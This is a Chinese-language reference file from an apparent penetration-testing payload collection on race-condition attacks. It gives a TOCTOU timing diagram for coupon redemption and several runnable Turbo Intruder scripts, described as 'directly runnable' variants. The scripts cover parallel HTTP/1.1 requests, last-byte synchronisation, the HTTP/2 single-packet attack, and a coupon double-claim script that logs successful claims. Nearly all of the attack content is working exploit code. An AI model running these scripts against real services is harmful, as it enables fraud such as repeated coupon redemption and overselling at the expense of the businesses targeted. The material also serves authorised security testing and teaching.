# payload 原文 · race-condition-modern

> 来源：DJ 原包 race-condition-modern.md，代码块原样搬入（5 块 / 45 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 一、TOCTOU 漏洞模型

```text
T0: 用户请求领取优惠券
T1: 后端检查 → 余额=1，允许领取
T2: 后端扣减 → 余额=0
T3: 返回成功

并发攻击：
T1: Thread A 检查 → 余额=1 ✓
T1: Thread B 检查 → 余额=1 ✓ (T2 未执行)
T2: Thread A 扣减 → 余额=0
T2: Thread B 扣减 → 余额=-1 (超卖)
```


## 2.1 HTTP/1.1 经典方法（已过时）

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           engine=Engine.BURP2)
    for i in range(30):
        engine.queue(target.req)
    engine.start(timeout=5)
```


## 2.2 HTTP/1.1 Last-Byte Sync（PortSwigger 2018）

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           engine=Engine.BURP2,
                           lastByteStart=20)  # 最后 20 字节同步发送
    for i in range(30):
        engine.queue(target.req)
    engine.start(timeout=5)
```


## 2.3 HTTP/2 Single-Packet Attack（James Kettle 2023 — 当前最佳）

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2,
                           maxRequests=1)  # 单连接单包
    for i in range(30):
        engine.queue(target.req)
    engine.start(timeout=5)
```


## 3.1 优惠券重复领取

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.HTTP2)
    for i in range(20):
        engine.queue(target.req)
    engine.start(timeout=5)

def handleResponse(req, interesting):
    table.add(req)
    if 'success' in req.response.lower():
        print(f"[+] 成功领取: {req.response}")
```
